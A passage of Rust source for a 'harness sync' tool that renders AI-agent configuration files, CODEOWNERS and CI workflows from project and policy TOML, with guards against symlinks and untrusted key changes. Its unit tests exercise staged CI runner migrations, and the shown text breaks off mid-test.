//! `harness sync` renders the generated files of design D-2 from `harness/project.toml` and
//! `harness/policy.toml`:
//!
//! - the managed section of `AGENTS.md`, filled from `harness/templates/AGENTS.md.in`
//!   (ruling R-13: placeholders are filled in the template's text; the block is never rebuilt);
//! - `CLAUDE.md` (the import on its first line), `.claude/settings.json` (`permissions.allow`, `ask`, `deny`
//!   without the harness hook entries of an earlier version; every other key and hook stays);
//! - `.codex/config.toml` (a managed block of top-level keys), `.codex/hooks.json` (the
//!   project's own hooks) and `.codex/rules/project.rules` (a managed block of prefix rules);
//! - with git and a forge: `CODEOWNERS` (a managed block) and the CI workflows (whole files).
//!
//! Each renderer takes the file's current text, so content outside the managed parts stays.
//! `--check` renders and compares, and the `generated-drift` check runs the same compare.

use std::path::{Path, PathBuf};

use crate::config::project::{FILE as PROJECT_FILE, Project, trusted};
use crate::exit::HarnessError;
use crate::policy::Policy;
use crate::scaffold::lock::{self, checked_path};

pub mod agents_md;
pub mod ci;
pub mod codeowners;
pub mod codex;
pub mod hooks;
pub mod settings;

/// The template text of the `AGENTS.md` managed section, installed by `init`.
pub const AGENTS_TEMPLATE: &str = "harness/templates/AGENTS.md.in";

/// The start marker of a managed block in a file with `#` comments.
pub const HASH_START: &str = "# harness:managed:start";
/// The end marker of a managed block in a file with `#` comments.
pub const HASH_END: &str = "# harness:managed:end";

/// One generated file: its path under the root and the text `sync` writes.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Output {
    /// The path, relative to the root, with `/` between parts.
    pub path: String,
    /// The full text.
    pub text: String,
    /// True for a file `sync` writes whole (the CI workflows), with no managed block that keeps
    /// the project's own text. Such a file that holds the project's own text is never
    /// overwritten ([`write_guarded`]).
    pub whole: bool,
}

/// Which existing whole-file outputs [`write_guarded`] may overwrite.
#[derive(Clone, Copy, Debug)]
pub enum Prior<'a> {
    /// Any: the project keeps no record of what sync wrote (no `harness/harness.lock`).
    Overwrite,
    /// None: `harness init`, where an existing file is the project's own.
    KeepExisting,
    /// Those whose bytes still have the digest sync last wrote, by path (the generated
    /// entries of `harness/harness.lock`).
    Recorded(&'a std::collections::BTreeMap<String, String>),
}

/// What [`write_guarded`] did.
#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct Written {
    /// Each path written.
    pub written: Vec<String>,
    /// Each path kept as the project's, with the `.harness-new` copy written next to it.
    pub kept: Vec<String>,
}

impl Written {
    /// One report line per kept file of the project at `root`, prefixed by `command`.
    #[must_use]
    pub fn kept_lines(&self, root: &Path, command: &str) -> Vec<String> {
        self.kept
            .iter()
            .map(|path| {
                format!(
                    "{command}: kept the project's {path}; the generated copy is \
                     {path}{NEW_SUFFIX}. {}",
                    settle(root, path)
                )
            })
            .collect()
    }
}

/// The steps that settle `path`, a file sync keeps as the project's own.
fn settle(root: &Path, path: &str) -> String {
    let copy = format!("{path}{NEW_SUFFIX}");
    let meta = std::fs::symlink_metadata(root.join(path));
    if meta.is_ok_and(|meta| meta.file_type().is_symlink()) {
        return format!(
            "It is a link, which sync never writes through: delete the link, run `harness \
             sync`, then delete {copy}"
        );
    }
    if path.starts_with(".github/workflows/") {
        return format!(
            "To run both, move {path} to another name in .github/workflows, run `harness \
             sync`, then delete {copy}"
        );
    }
    format!("Merge the two by hand into {path}, then delete {copy}")
}

/// The paths among `outputs` that a plain `harness sync` keeps as the project's own, each with
/// the steps that settle it.
///
/// # Errors
///
/// Returns the error of `harness/harness.lock`.
pub fn unsettled(
    root: &Path,
    outputs: &[Output],
) -> Result<std::collections::BTreeMap<String, String>, HarnessError> {
    let lock = lock::Lock::load(root)?;
    let digests = lock.as_ref().map(recorded);
    let prior = digests.as_ref().map_or(Prior::Overwrite, Prior::Recorded);
    Ok(outputs
        .iter()
        .filter(|output| is_projects_own(&root.join(&output.path), output, prior))
        .map(|output| (output.path.clone(), settle(root, &output.path)))
        .collect())
}

/// The digest of each generated file `lock` records, by path.
fn recorded(lock: &lock::Lock) -> std::collections::BTreeMap<String, String> {
    lock.files
        .iter()
        .filter(|entry| entry.class == lock::Class::Generated)
        .map(|entry| (entry.path.clone(), entry.sha256.clone()))
        .collect()
}

/// What to tell the person before `outputs` are written: the permission rules they change, the
/// Codex keys the project sets itself, and a missing code owner. Each line starts with
/// `command`.
///
/// # Errors
///
/// Returns the config error of a bad project or policy file.
pub fn notes(root: &Path, outputs: &[Output], command: &str) -> Result<Vec<String>, HarnessError> {
    let mut out = Vec::new();
    for output in outputs {
        let current = std::fs::read_to_string(root.join(&output.path)).ok();
        match output.path.as_str() {
            settings::PATH => out.extend(settings::notes(current.as_deref(), &output.text)),
            codex::CONFIG => out.extend(codex::notes(
                current.as_deref().unwrap_or_default(),
                &Policy::load(root)?,
            )?),
            ".github/workflows/ci.yml" => {
                out.extend(owner_note(&Project::load(root)?));
                if root.join(".github/workflows/owner-approval.yml").exists() {
                    out.push("review and remove the retired .github/workflows/owner-approval.yml in a PR. Sync leaves existing files intact.".to_owned());
                }
            }
            path if path.ends_with("CODEOWNERS") => {
                let lines = current.iter().flat_map(|text| text.lines());
                let own = |line: &str| !line.trim().is_empty() && !line.starts_with('#');
                let is_new = !current
                    .as_ref()
                    .is_some_and(|text| text.contains(HASH_START));
                if is_new && lines.into_iter().any(own) {
                    out.push(format!(
                        "the block at the end of {path} now names the owner of each path in it. \
                         GitHub takes the last line that matches, so your own lines count for \
                         the other paths"
                    ));
                }
            }
            _ => {}
        }
    }
    Ok(out
        .into_iter()
        .map(|note| format!("{command}: {note}"))
        .collect())
}

/// Says `notes` on stderr when a write fails: the retry compares with files already replaced.
pub(crate) fn say_notes(notes: &[String]) {
    for note in notes {
        let _said = crate::output::error_line(note);
    }
}

/// One line per Codex key the project sets to another value than the policy's: no fault, so
/// `sync --check` and a `verify` run with `generated-drift` only name it.
///
/// # Errors
///
/// Returns the config error of a bad project or policy file, or of the Codex config.
pub fn key_notes(root: &Path) -> Result<Vec<String>, HarnessError> {
    let Ok(current) = std::fs::read_to_string(root.join(codex::CONFIG)) else {
        return Ok(Vec::new());
    };
    let tools = Project::load(root)?.agents.tools;
    if !tools.iter().any(|name| name == "codex") || !root.join(crate::policy::FILE).is_file() {
        return Ok(Vec::new());
    }
    let notes = codex::notes(&current, &Policy::load(root)?)?;
    Ok(notes.iter().map(|note| format!("note: {note}")).collect())
}

/// Parses each file that `init` keeps or renders into from its own text, so that one it cannot
/// read or write stops `init` before it writes.
///
/// # Errors
///
/// Returns [`HarnessError::Config`] for a file that does not parse or is outside the root.
pub fn check_existing(root: &Path) -> Result<(), HarnessError> {
    let path = checked_path(root, PROJECT_FILE)?;
    let project = if path.is_file() {
        Project::parse(&crate::config::read(&path)?, &path)?
    } else {
        Project::default()
    };
    if root.join(crate::policy::FILE).is_file() {
        Policy::load(root)?;
    }
    let kept = |file| Ok::<_, HarnessError>(checked_path(root, file)?.is_file());
    if kept("harness/gates.toml")? {
        crate::config::gates::GatesFile::load(root)?;
    }
    if kept("harness/quality.toml")? {
        crate::config::quality::QualityFile::load(root)?;
    }
    if kept("harness/tools.toml")? {
        crate::config::tools::ToolsFile::load(root)?;
    }
    let text = |file: &str| -> Result<String, HarnessError> {
        Ok(std::fs::read_to_string(checked_path(root, file)?).unwrap_or_default())
    };
    let has = |agent: &str| project.agents.tools.iter().any(|name| name == agent);
    if has("claude") {
        settings::object(settings::PATH, &text(settings::PATH)?)?;
    }
    if has("codex") {
        settings::object(codex::HOOKS, &text(codex::HOOKS)?)?;
        codex::own_keys(&text(codex::CONFIG)?)?;
    }
    Ok(())
}

/// Warn when generated CODEOWNERS cannot name the project owner.
fn owner_note(project: &Project) -> Option<String> {
    let why = match project.owner.login() {
        None => "no owner is set",
        Some(login)
            if login.len() > 39
                || login.starts_with('-')
                || login.ends_with('-')
                || !login
                    .bytes()
                    .all(|byte| byte.is_ascii_alphanumeric() || byte == b'-') =>
        {
            "invalid owner login"
        }
        Some(_) => return None,
    };
    Some(format!(
        "warning: {why}. Set [owner] login in {PROJECT_FILE} for CODEOWNERS, then run `harness sync`"
    ))
}

/// The suffix of a generated copy written next to the project's own file.
const NEW_SUFFIX: &str = crate::scaffold::install::NEW_SUFFIX;

/// What the renderers read.
#[derive(Debug)]
pub struct Inputs<'a> {
    /// The project root.
    pub root: &'a Path,
    /// `harness/project.toml`.
    pub project: &'a Project,
    /// The same file as a raw table, for the placeholders.
    pub raw: &'a toml::Table,
    /// `harness/policy.toml`.
    pub policy: &'a Policy,
    /// True when the project uses git.
    pub git: bool,
}

impl Inputs<'_> {
    /// The default branch.
    #[must_use]
    pub fn default_branch(&self) -> &str {
        self.project
            .workspace
            .default_branch
            .as_deref()
            .unwrap_or("main")
    }

    /// The packs the project lists, with `core`.
    #[must_use]
    pub fn packs(&self) -> Vec<String> {
        self.project.all_packs()
    }

    /// The current text of `path`, or `None`.
    ///
    /// # Errors
    ///
    /// Returns the error of [`crate::own_paths::check_link`]: a generated file would then hold
    /// the text of a file elsewhere.
    pub fn current(&self, path: &str) -> Result<Option<String>, HarnessError> {
        crate::own_paths::check_link(self.root, path)?;
        Ok(std::fs::read_to_string(self.root.join(path)).ok())
    }

    /// True when `sync` writes the files of `agent`.
    #[must_use]
    pub fn has_agent(&self, agent: &str) -> bool {
        self.project.agents.tools.iter().any(|name| name == agent)
    }
}

/// Every generated file of the project at `root`, rendered against its current text.
///
/// # Errors
///
/// Returns [`HarnessError::Config`] for a missing or invalid `project.toml` or
/// `policy.toml`, or a placeholder the project file lacks.
pub fn render(root: &Path) -> Result<Vec<Output>, HarnessError> {
    Ok(render_held(root, None)?.outputs)
}

/// What [`render_held`] gives: the files, and the trust-bearing keys the head copy changed,
/// which the render took from the trusted copy instead.
#[derive(Clone, Debug)]
pub struct Rendered {
    /// Every generated file.
    pub outputs: Vec<Output>,
    /// Each trust-bearing key held at the trusted copy's value, as `table.key`.
    pub held: Vec<String>,
    /// Valid runner commit used by the render, after applying the trusted settings.
    pub runner_pin: Option<String>,
}

/// [`render`], with the trust-bearing keys of `harness/project.toml` from the trusted copy
/// (ruling R-80): the copy at `trusted`, else at [`trusted::rev`] in a git checkout. With no
/// such copy, such as before the first commit or with no VCS, the head copy renders.
///
/// # Errors
///
/// As [`render`], and the error of git.
pub fn render_held(root: &Path, trusted: Option<&str>) -> Result<Rendered, HarnessError> {
    let text = crate::config::read(&root.join(PROJECT_FILE))?;
    let (merged, git, owner_dir) = render_settings(root, &text, trusted)?;
    let policy = Policy::load(root)?;
    let inputs = Inputs {
        root,
        project: &merged.project,
        raw: &merged.raw,
        policy: &policy,
        git,
    };
    Ok(Rendered {
        outputs: render_for(&inputs, &owner_dir)?,
        held: merged.held,
        runner_pin: ci::runner_rev(&merged.project)
            .and_then(Result::ok)
            .map(str::to_owned),
    })
}

/// Use the same trusted keys for an upgrade preview and the actual render.
/// A preview can supply the project text after pending migrations.
pub(crate) fn render_settings(
    root: &Path,
    text: &str,
    trusted: Option<&str>,
) -> Result<(trusted::Trusted, bool, String), HarnessError> {
    let head = Project::parse(text, &root.join(PROJECT_FILE))?;
    let git = crate::vcs::is_git(root, &head);
    let rev = match trusted {
        Some(rev) => Some(rev.to_owned()),
        None if git => trusted::rev(root, &head, None)?,
        None => None,
    };
    // Only CODEOWNERS follows the branch crate path. CI must see the trusted
    // path even when CODEOWNERS and the workflow are rendered in one sync.
    let mut merged = trusted::merge(root, text, rev.as_deref(), &[])?;
    merged.held.retain(|key| {
        key.split_once('.')
            .is_none_or(|parts| !trusted::RENDERED_FROM_HEAD.contains(&parts))
    });
    Ok((merged, git, head.harness.crate_dir))
}

/// [`render`] from loaded inputs.
///
/// # Errors
///
/// Returns [`HarnessError::Config`] for a placeholder the project file lacks.
pub fn render_with(inputs: &Inputs<'_>) -> Result<Vec<Output>, HarnessError> {
    render_for(inputs, &inputs.project.harness.crate_dir)
}

/// The path of each file [`render_for`] gives for `project`.
fn output_paths(root: &Path, project: &Project) -> Vec<String> {
    let agents = &project.agents;
    let has = |agent: &str| agents.tools.iter().any(|name| name == agent);
    let mut paths = vec![agents.root_map.clone()];
    if has("claude") {
        paths.extend([agents.claude_file.clone(), settings::PATH.to_owned()]);
    }
    if has("codex") {
        paths.extend([codex::CONFIG, codex::HOOKS, codex::RULES].map(str::to_owned));
    }
    if crate::vcs::is_git(root, project) && project.forge.kind == "github" {
        paths.push(codeowners::path(project));
        paths.extend([ci::CI, ci::SCHEDULED].map(str::to_owned));
    }
    paths
}

/// Checks, before the first write, every path `sync` writes for `project`, the lock included.
/// `init` and `upgrade` call it before they change a file; each render does too.
///
/// A branch picks the names of the agent maps and `CODEOWNERS`, and much of their text. So the
/// names stay those of such files: a tool under `.harness` or a file git ignores is none.
///
/// # Errors
///
/// Returns [`HarnessError::Config`] for a path that leaves the root, enters a git folder or has
/// another kind of name, and [`HarnessError::Environment`] for a linked lock.
pub(crate) fn check_paths(root: &Path, project: &Project) -> Result<(), HarnessError> {
    let refuse = |key: &str, path: &str, wants: &str| {
        Err(HarnessError::Config {
            path: root.join(PROJECT_FILE),
            line: None,
            message: format!("{key} is `{path}`; sync writes only {wants} there"),
        })
    };
    let agents = &project.agents;
    for (key, path) in [
        ("[agents] root_map", &agents.root_map),
        ("[agents] claude_file", &agents.claude_file),
    ] {
        let end = Path::new(path).extension();
        if !end.is_some_and(|end| end.eq_ignore_ascii_case("md")) {
            return refuse(key, path, "an `.md` file");
        }
    }
    let owners = codeowners::path(project);
    if !Path::new(&owners).ends_with("CODEOWNERS") {
        return refuse("[forge] codeowners", &owners, "a file named `CODEOWNERS`");
    }
    crate::own_paths::check_link(root, AGENTS_TEMPLATE)?;
    for path in output_paths(root, project) {
        checked_path(root, &path)?;
        crate::own_paths::check_link(root, &path)?;
    }
    lock::checked_file(root, lock::FILE).map(drop)
}

fn render_for(inputs: &Inputs<'_>, owner_dir: &str) -> Result<Vec<Output>, HarnessError> {
    check_paths(inputs.root, inputs.project)?;
    crate::config::project::check_staged(inputs.project, inputs.policy)?;
    let mut out = Vec::new();
    out.extend(agents_md::render(inputs)?);
    if inputs.has_agent("claude") {
        out.push(settings::render(inputs)?);
    }
    if inputs.has_agent("codex") {
        out.extend(codex::render(inputs)?);
    }
    if inputs.git && inputs.project.forge.kind == "github" {
        out.push(codeowners::render_for(inputs, owner_dir)?);
        out.extend(ci::render(inputs));
    }
    Ok(out)
}

/// The paths among `outputs` whose file differs from the rendered text or is missing.
#[must_use]
pub fn drift(root: &Path, outputs: &[Output]) -> Vec<String> {
    outputs
        .iter()
        .filter(|output| !has_text(&root.join(&output.path), output))
        .map(|output| output.path.clone())
        .collect()
}

/// True when the file at `path` holds the text of `output`.
fn has_text(path: &Path, output: &Output) -> bool {
    std::fs::read_to_string(path).is_ok_and(|text| text == output.text)
}

/// Writes each output that differs.
///
/// # Errors
///
/// Returns [`HarnessError::Config`] for a path that leaves the root.
/// Returns [`HarnessError::Environment`] when a file cannot be written.
/// Returns [`HarnessError::PendingCopy`] if an existing proposal cannot be reused.
pub fn write(root: &Path, outputs: &[Output]) -> Result<Vec<String>, HarnessError> {
    Ok(write_guarded(root, outputs, Prior::Overwrite)?.written)
}

/// Writes each output that differs, as [`write()`], except where the file is the project's own:
/// a link at the output path, a file that is no UTF-8 text, or an existing whole-file output
/// (see [`Output::whole`]) that `prior` does not let sync overwrite. Such a file stays, and the rendered text goes next to
/// it as `<path>.harness-new` (ruling R-10). A managed-block output keeps the project's text
/// outside its block, so it is always written.
///
/// # Errors
///
/// Returns [`HarnessError::Config`] for a path that leaves the root. The render checked every
/// path before the first write, and each write checks its own again.
/// Returns [`HarnessError::Environment`] when a file cannot be written.
/// Returns [`HarnessError::PendingCopy`] if an existing proposal cannot be reused.
pub fn write_guarded(
    root: &Path,
    outputs: &[Output],
    prior: Prior<'_>,
) -> Result<Written, HarnessError> {
    let mut done = Written::default();
    for output in outputs {
        let path = root.join(&output.path);
        if has_text(&path, output) {
            continue;
        }
        if is_projects_own(&path, output, prior) {
            let copy = format!("{}{NEW_SUFFIX}", output.path);
            crate::scaffold::install::write_copy(root, &copy, output.text.as_bytes())?;
            done.kept.push(output.path.clone());
        } else {
            write_inside(root, &output.path, &output.text)?;
            done.written.push(output.path.clone());
        }
    }
    Ok(done)
}

/// [`write_guarded`] with the record of `harness/harness.lock`: a whole-file output is
/// replaced only while it holds what sync last wrote. With no lock, as in a hand-written
/// harness, every output is replaced. The lock then records each output the disk now holds.
///
/// # Errors
///
/// Returns the error of the lock or of a write.
/// Returns [`HarnessError::PendingCopy`] if an existing proposal cannot be reused.
pub fn write_recorded(root: &Path, outputs: &[Output]) -> Result<Written, HarnessError> {
    let Some(mut lock) = lock::Lock::load(root)? else {
        // With no lock every file is replaced, the project's own among them.
        if crate::scaffold::unfinished::found(root) {
            return Err(HarnessError::Usage(
                "`harness init` did not finish here; run `harness init` again".to_owned(),
            ));
        }
        return write_guarded(root, outputs, Prior::Overwrite);
    };
    let digests = recorded(&lock);
    let done = write_guarded(root, outputs, Prior::Recorded(&digests))?;
    let before = lock.clone();
    for output in outputs
        .iter()
        .filter(|output| !done.kept.contains(&output.path))
    {
        lock.set(crate::scaffold::upgrade::generated(
            &output.path,
            &output.text,
        ));
    }
    if lock != before {
        lock.write(root)?;
    }
    Ok(done)
}

/// True when the existing file at `path` is the project's own, so sync keeps it: a link (sync
/// never writes through one), a file that cannot be read as text, or a whole-file output that
/// `prior` does not let sync replace.
fn is_projects_own(path: &Path, output: &Output, prior: Prior<'_>) -> bool {
    let Ok(meta) = std::fs::symlink_metadata(path) else {
        return false;
    };
    if meta.file_type().is_symlink() {
        return true;
    }
    if !output.whole {
        // Rendered as if it were missing, so the text outside the block would be lost.
        return std::fs::read_to_string(path).is_err();
    }
    match prior {
        Prior::Overwrite => false,
        Prior::KeepExisting => true,
        Prior::Recorded(digests) => std::fs::read(path).map_or(true, |bytes| {
            digests.get(&output.path) != Some(&lock::digest(&bytes))
        }),
    }
}

/// Writes `text` to `path`, making its folder first. A link at `path` is refused: harness
/// never writes through one, as it would change the file the link names.
///
/// # Errors
///
/// Returns [`HarnessError::Environment`] when the folder or file cannot be written, or `path`
/// is a link.
pub fn write_file(path: &Path, text: &str) -> Result<(), HarnessError> {
    refuse_link(path)?;
    if let Some(parent) = path.parent() {
        std::fs::create_dir_all(parent).map_err(|error| unwritable(parent, &error))?;
    }
    crate::swap::replace_kept(path, text.as_bytes())
}

/// [`write_file`] for `path` of the project at `root`, which no folder link may lead out of it.
///
/// # Errors
///
/// Returns [`HarnessError::Config`] for a path that leaves the root, and the errors of
/// [`write_file`].
pub fn write_inside(root: &Path, path: &str, text: &str) -> Result<(), HarnessError> {
    write_file(&checked_path(root, path)?, text)
}

pub(crate) fn refuse_link(path: &Path) -> Result<(), HarnessError> {
    if std::fs::symlink_metadata(path).is_ok_and(|meta| meta.file_type().is_symlink()) {
        return Err(HarnessError::Environment {
            what: format!(
                "{} is a link, and harness never writes through one",
                path.display()
            ),
            install: "replace the link with a real file, or remove it".to_owned(),
        });
    }
    Ok(())
}

fn unwritable(path: &Path, error: &std::io::Error) -> HarnessError {
    HarnessError::Environment {
        what: format!("cannot write {}: {error}", path.display()),
        install: "check the folder permissions".to_owned(),
    }
}

/// `text` with each `{{name}}` filled: `runner` is `[project] runner`; any other name is a
/// dotted key path into `raw`, whose value is a string, number or bool.
///
/// # Errors
///
/// Returns [`HarnessError::Config`] naming a placeholder the project file lacks.
pub fn fill(text: &str, raw: &toml::Table, runner: &str) -> Result<String, HarnessError> {
    let mut out = String::with_capacity(text.len());
    let mut rest = text;
    while let Some(start) = rest.find("{{") {
        out.push_str(rest.get(..start).unwrap_or_default());
        let after = rest.get(start + 2..).unwrap_or_default();
        let Some(end) = after.find("}}") else {
            out.push_str(rest.get(start..).unwrap_or_default());
            return Ok(out);
        };
        let name = after.get(..end).unwrap_or_default().trim();
        out.push_str(&lookup(name, raw, runner)?);
        rest = after.get(end + 2..).unwrap_or_default();
    }
    out.push_str(rest);
    Ok(out)
}

fn lookup(name: &str, raw: &toml::Table, runner: &str) -> Result<String, HarnessError> {
    if name == "runner" {
        return Ok(runner.to_owned());
    }
    let mut value: Option<&toml::Value> = None;
    let mut table = Some(raw);
    for part in name.split('.') {
        value = table.and_then(|current| current.get(part));
        table = value.and_then(toml::Value::as_table);
    }
    let default = Project::default();
    match value {
        None if name == "project.name" => Ok(default.project.name),
        None if name == "project.description" => Ok(default.project.description),
        None if name == "workspace.default_branch" => Ok("main".to_owned()),
        Some(toml::Value::String(text)) => Ok(text.clone()),
        Some(toml::Value::Integer(number)) => Ok(number.to_string()),
        Some(toml::Value::Boolean(flag)) => Ok(flag.to_string()),
        _ => Err(HarnessError::Config {
            path: PathBuf::from(PROJECT_FILE),
            line: None,
            message: format!(
                "placeholder `{{{{{name}}}}}` names no string, number or bool in the project file"
            ),
        }),
    }
}

/// `current` with the block between `start` and `end` (marker lines included) replaced by
/// `block`, which holds its own markers. With no markers in `current`, `block` goes first and
/// `current` follows it; with no `current`, the result is `block`.
#[must_use]
pub fn replace_block(current: Option<&str>, block: &str, start: &str, end: &str) -> String {
    let Some(current) = current else {
        return block.to_owned();
    };
    let found = current.find(start).and_then(|begin| {
        current
            .get(begin..)
            .and_then(|tail| tail.find(end))
            .map(|offset| (begin, begin + offset + end.len()))
    });
    match found {
        Some((begin, stop)) => {
            let stop = if current.get(stop..stop + 1) == Some("\n") {
                stop + 1
            } else {
                stop
            };
            format!(
                "{}{block}{}",
                current.get(..begin).unwrap_or_default(),
                current.get(stop..).unwrap_or_default()
            )
        }
        None if current.trim().is_empty() => block.to_owned(),
        None => format!("{block}\n{current}"),
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::fixture::Fixture;

    const BASE_PROJECT: &str = "version = 1\n[project]\nname = \"demo\"\n\
                                [owner]\nlogin = \"owner\"\n[workspace]\nvcs = \"git\"\n\
                                default_branch = \"main\"\n[forge]\nkind = \"github\"\n\
                                [ci]\nsetup = []\n";

    /// A git project on `main` whose generated files `sync` wrote, then the branch `feat/x`.
    fn synced(test: &str) -> Fixture {
        let fixture = sync_main(test, BASE_PROJECT);
        fixture.git(&["switch", "--quiet", "-c", "feat/x"]);
        fixture
    }

    fn make_migration() -> (String, String, String) {
        let active = format!(
            "{BASE_PROJECT}[harness]\ncrate_dir = ''\ntemplate_repo = 'https://example.test/t'\nrunner_rev = '{}'\n",
            "a".repeat(40)
        );
        let revision = "b".repeat(64);
        let settings = format!(
            "setup = ['echo next']\nrunner_fingerprint = '{}'\nrunner_archive = 'file:{}'\nrequire_runner_binary = true",
            "c".repeat(64),
            "d".repeat(64)
        );
        let staged = format!("{active}[next_ci]\nrunner_rev = '{revision}'\n{settings}\n");
        let target = active
            .replace(&"a".repeat(40), &revision)
            .replace("setup = []", &settings);
        (active, staged, target)
    }

    fn sync_main(name: &str, project: &str) -> Fixture {
        let fixture = Fixture::new(name);
        fixture.write(PROJECT_FILE, project);
        fixture.write(
            crate::policy::FILE,
            include_str!("../../template/harness/policy.toml"),
        );
        fixture.git_init();
        fixture.commit("base");
        write(fixture.root(), &render(fixture.root()).unwrap()).unwrap();
        fixture.commit("sync");
        fixture
    }

    mod runner_upgrade;

    #[test]
    fn next_ci_keeps_both_merges_in_sync() {
        let (active, staged, target) = make_migration();
        let fixture = sync_main("next_ci_merges", &active);
        let root = fixture.root();
        fixture.git(&["switch", "-qc", "stage"]);
        fixture.write(PROJECT_FILE, &staged);
        fixture.commit("propose");
        let unchanged = || {
            let old = render_held(root, None).unwrap();
            assert_eq!(old.held, Vec::<String>::new());
            assert_eq!(old.runner_pin, Some("a".repeat(40)));
            assert_eq!(drift(root, &old.outputs), Vec::<String>::new());
        };
        unchanged();
        fixture.git(&["switch", "-q", "main"]);
        fixture.git(&["merge", "--ff-only", "stage"]);
        unchanged();
        fixture.git(&["switch", "-qc", "activate"]);
        unchanged();
        fixture.write(PROJECT_FILE, &target);
        let next = render_held(root, None).unwrap();
        assert_eq!(next.runner_pin, Some("b".repeat(64)));
        assert_eq!(next.held, Vec::<String>::new());
        assert_eq!(drift(root, &next.outputs).len(), 2);
        for path in [
            ".github/workflows/ci.yml",
            ".github/workflows/scheduled.yml",
        ] {
            let text = text_of(&next.outputs, path);
            assert!(text.contains("echo next") && text.contains(&"b".repeat(64)));
        }
        write(root, &next.outputs).unwrap();
        fixture.commit("apply");
        fixture.git(&["switch", "-q", "main"]);
        fixture.git(&["merge", "--ff-only", "activate"]);
        assert_eq!(drift(root, &render(root).unwrap()), Vec::<String>::new());
    }

    /// The branch that applies a proposal can also remove a setting that nothing reads.
    #[test]
    fn next_ci_applies_while_an_unused_setting_goes() {
        let (active, staged, target) = make_migration();
        let unused = staged.replace("[forge]\n", "[forge]\nrulesets = ['main']\n");
        let fixture = sync_main("next_ci_unused", &active);
        fixture.write(PROJECT_FILE, &unused);
        fixture.commit("propose");
        fixture.git(&["switch", "-qc", "activate"]);
        fixture.write(PROJECT_FILE, &target);
        let next = render_held(fixture.root(), None).unwrap();
        assert_eq!(next.runner_pin, Some("b".repeat(64)));
        assert_eq!(next.held, Vec::<String>::new());
    }

    #[test]
    fn next_ci_needs_an_exact_proposal_at_the_merge_base() {
        let (active, staged, target) = make_migration();
        let fixture = sync_main("next_ci_refusals", &active);
        let root = fixture.root();
        let base = fixture.git(&["rev-parse", "HEAD"]);
        fixture.write(PROJECT_FILE, &staged);
        fixture.commit("stage");
        fixture.git(&["switch", "-qc", "activate"]);
        for wrong in [
            target.replace("echo next", "echo other"),
            target.replace(&"b".repeat(64), &"e".repeat(64)),
            target.replace(
                "require_runner_binary = true",
                "require_runner_binary = false",
            ),
            target.replace("login = \"owner\"", "login = \"other\""),
            target.replace("setup = ", "rust_components = []\nsetup = "),
            staged.replace("setup = []", "setup = ['echo next']"),
        ] {
            fixture.write(PROJECT_FILE, &wrong);
            let error = render_held(root, None).unwrap_err();
            assert!(
                matches!(error, HarnessError::Config { ref message, .. } if message.contains("proposal at the merge base")),
                "{error}"
            );
        }
        fixture.write(PROJECT_FILE, &active);
        assert_eq!(drift(root, &render(root).unwrap()), Vec::<String>::new());
        fixture.write(PROJECT_FILE, &target);
        let stale = render_held(root, Some(base.trim())).unwrap();
        assert_eq!(stale.runner_pin, Some("a".repeat(40)));
        assert!(stale.held.iter().any(|key| key == "ci.setup"));
        assert_eq!(drift(root, &stale.outputs), Vec::<String>::new());
    }

    #[test]
    fn next_ci_rejects_unknown_keys_and_obsolete_binary_pins() {
        let (active, staged, target) = make_migration();
        let path = Path::new(PROJECT_FILE);
        Project::parse(&staged, path).unwrap();
        for wrong in [
            staged.replace(&"b".repeat(64), "1234"),
            staged.replace(&"c".repeat(64), "invalid"),
            staged.replace("file:", "other:"),
            staged.replace("crate_dir = ''", "crate_dir = 'runner'"),
            format!("{staged}install_harness = 'other'\n"),
            format!("{staged}schedule = []\n"),
            format!("{target}[next_ci]\nrunner_rev = '{}'\n", "e".repeat(40)),
            format!(
                "{active}[next_ci]\nrunner_rev = '{}'\nrequire_runner_binary = true\n",
                "c".repeat(40)
            ),
        ] {
            assert!(Project::parse(&wrong, path).is_err(), "accepted {wrong}");
        }
    }

    #[test]
    fn next_ci_enables_rust_on_runner_miss_only_after_review() {
        let (_, staged, target) = make_migration();
        let change = |text: String| {
            text.replace("require_runner_binary = true", "rust_on_runner_miss = true")
                .replace("[ci]\n", "[ci]\nrust_components = []\n")
        };
        let fixture = sync_main("next_ci_rust", &change(staged));
        let root = fixture.root();
        assert!(
            !text_of(&render(root).unwrap(), ".github/workflows/ci.yml").contains("id: runner")
        );
        fixture.git(&["switch", "-qc", "apply"]);
        let next = change(target);
        fixture.write(PROJECT_FILE, &next);
        let activated = render_held(root, None).unwrap();
        assert_eq!(activated.held, Vec::<String>::new());
        assert_eq!(
            text_of(&activated.outputs, ".github/workflows/ci.yml")
                .matches("id: runner")
                .count(),
            2
        );
        fixture.write(
            PROJECT_FILE,
            &next.replace("rust_on_runner_miss = true", "rust_on_runner_miss = false"),
        );
        let error = render_held(root, None).unwrap_err();
        assert!(
            error.to_string().contains("proposal at the merge base"),
            "{error}"
        );
    }

    #[test]
    fn next_ci_names_the_pin_to_correct() {
        let (_, staged, _) = make_migration();
        let wrong = staged.replace(&"b".repeat(64), "1234");
        let error = Project::parse(&wrong, Path::new(PROJECT_FILE)).unwrap_err();
        let message = error.to_string();
        assert!(
            message.contains("`[next_ci]`")
                && message.contains("\nhelp: ")
                && message.contains("`runner_rev`"),
            "{message}"
        );
    }

    #[test]
    fn tier_setup_requires_the_exact_reviewed_proposal() {
        let (_, _, current) = make_migration();
        let current = current.replace("[project]", "[project]\nrunner_version = '0.2.1'");
        let settings = "setup_fast = ['echo fast-only']\nsetup_full = ['echo full-only']\ntool_install = 'tier'\n";
        let target = current.replace("[ci]\n", &format!("[ci]\n{settings}"));
        let staged = format!(
            "{current}[next_ci]\nrunner_rev = '{}'\n{settings}",
            "b".repeat(64)
        );
        let fixture = sync_main("next_ci_tier_setup", &staged);
        fixture.git(&["switch", "-qc", "job-setup"]);
        fixture.write(
            PROJECT_FILE,
            &target.replace("echo fast-only", "echo other"),
        );
        let error = render_held(fixture.root(), None).unwrap_err();
        assert!(
            error.to_string().contains("proposal at the merge base"),
            "{error}"
        );
        fixture.write(PROJECT_FILE, &target);
        let rendered = render_held(fixture.root(), None).unwrap();
        assert_eq!(rendered.held, Vec::<String>::new());
        let ci = text_of(&rendered.outputs, ".github/workflows/ci.yml");
        let (fast, rest) = ci.split_once("  full:\n").unwrap();
        let (full, other) = rest.split_once("  required:\n").unwrap();
        for (job, tier, excluded) in [(fast, "fast", "full"), (full, "full", "fast")] {
            let shared = job.find("echo next").unwrap();
